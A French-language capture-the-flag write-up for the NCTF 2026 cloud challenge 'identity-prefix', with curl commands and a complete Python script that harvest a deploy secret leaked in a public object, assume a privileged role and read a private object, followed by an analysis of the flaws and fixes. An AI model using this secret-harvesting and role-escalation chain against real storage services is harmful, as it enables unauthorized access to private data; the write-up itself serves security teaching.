---
title: "NCTF 2026 : identity-prefix (escalade de rôle sur stockage d'objets)"
description: "Grimper de rôle en rôle dans un stockage d'objets pour lire un préfixe privé."
date: 2026-11-30 13:10:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, cloud]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Cloud (escalade de rôle sur stockage d'objets) |
| **Flag** | `NCTF{db84e01fef7c6ddf64cdc878}` |
| **Résolu par** | **5KY11D01** |

---

![identity-prefix : aperçu](/assets/img/posts/nctf/nctf-identity-prefix-01-brief.svg){: .shadow .rounded-10 }


### Write-up de identity-prefix

Un petit service « cloud » stocke des objets par préfixe (`public/...` lisibles par tous, `private/...` non). Le flag est dans `private/`. On grimpe en privilèges pour le lire. Le même exploit marche pour toute la famille `*-prefix` (artifacts, backup, billing, cdn, gateway, identity).

> L'URL d'instance ci-dessous est propre à chaque joueur et éphémère.
{: .prompt-info }

#### Endpoints

- `GET /list?prefix=public/` renvoie la liste des clés publiques.
- `GET /get?key=<clé>` renvoie le `body` d'un objet.
- `GET /assume?secret=<deploy_secret>` échange un secret contre un jeton de rôle (`X-Role-Token`).
- `GET /get?key=<clé privée>` avec le header `X-Role-Token` lit un objet privé.

#### Exploitation

Lister les objets publics, lire chacun, et trouver un `deploy_secret` fuité :

```bash
curl -s "https://xe3my7kfu4t3fftd.t.ctf.tg/list?prefix=public/"
# {"keys": ["public/README.md", "public/deploy.txt", "public/logo.png"]}
curl -s "https://xe3my7kfu4t3fftd.t.ctf.tg/get?key=public/deploy.txt"
# {"body": "...\ndeploy_secret=s3cr3t-deploy-xxxxx\n"}
```

Assumer le rôle avec ce secret, puis lire `private/flag` directement (lister `private/` reste bloqué, mais la lecture directe par nom connu fonctionne) :

```bash
curl -s "https://xe3my7kfu4t3fftd.t.ctf.tg/assume?secret=s3cr3t-deploy-xxxxx"
# {"role": "backup-restore", "token": "ROLE-TOKEN-aaaabbbbcccc"}
curl -s -H "X-Role-Token: ROLE-TOKEN-aaaabbbbcccc" \
     "https://xe3my7kfu4t3fftd.t.ctf.tg/get?key=private/flag"
# {"body": "NCTF{db84e01fef7c6ddf64cdc878}"}
```

Exploit complet :

```python
import re, sys, requests
base = sys.argv[1].rstrip("/")
keys = requests.get(f"{base}/list", params={"prefix": "public/"}).json()["keys"]
secret = None
for key in keys:
    body = requests.get(f"{base}/get", params={"key": key}).json().get("body", "")
    m = re.search(r"deploy_secret=(\S+)", body)
    if m: secret = m.group(1)
token = requests.get(f"{base}/assume", params={"secret": secret}).json()["token"]
body = requests.get(f"{base}/get", params={"key": "private/flag"},
                    headers={"X-Role-Token": token}).json()["body"]
print(re.search(r"NCTF\{[^}]+\}", body).group(0))
```

**Flag :** `NCTF{db84e01fef7c6ddf64cdc878}`

#### La logique et les failles

Trois erreurs cloud classiques. (a) Un **secret de déploiement stocké dans un objet public**, lisible par tous. (b) Ce secret permet d'**assumer un rôle privilégié** (`backup-restore`) sans autre contrôle (pas de restriction d'origine, pas de limite). (c) **Autorisation incohérente :** lister `private/` est interdit, mais lire un objet privé par son nom exact est autorisé dès qu'on présente le jeton de rôle ; comme `private/flag` est devinable, l'obfuscation des noms ne protège rien. Un secret public ouvre la porte à un rôle qui lit les données privées.

#### Comment corriger toutes les failles

- **Ne jamais stocker de secret dans un objet public.** Scanner les buckets pour détecter des secrets, et déplacer toute config sensible dans un coffre (vault/KMS), hors des objets servis.
- **Durcir `/assume` :** un secret de déploiement ne doit pas suffire à obtenir un rôle depuis l'extérieur. Exiger une authentification forte, restreindre par IP/origine, lier le jeton à un contexte, le faire expirer vite, et le rendre révocable.
- **Autorisations cohérentes et moindre privilège :** si `list` sur `private/` est interdit, `get` sur `private/*` doit l'être aussi (sauf besoin explicite). Le rôle `backup-restore` ne devrait pas pouvoir lire le flag ; appliquer des politiques qui limitent précisément quelles clés chaque rôle peut lire.
- **Ne pas compter sur des noms « secrets » :** la sécurité ne doit jamais reposer sur le fait de ne pas deviner `private/flag`.


![identity-prefix : exécution](/assets/img/posts/nctf/nctf-identity-prefix-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
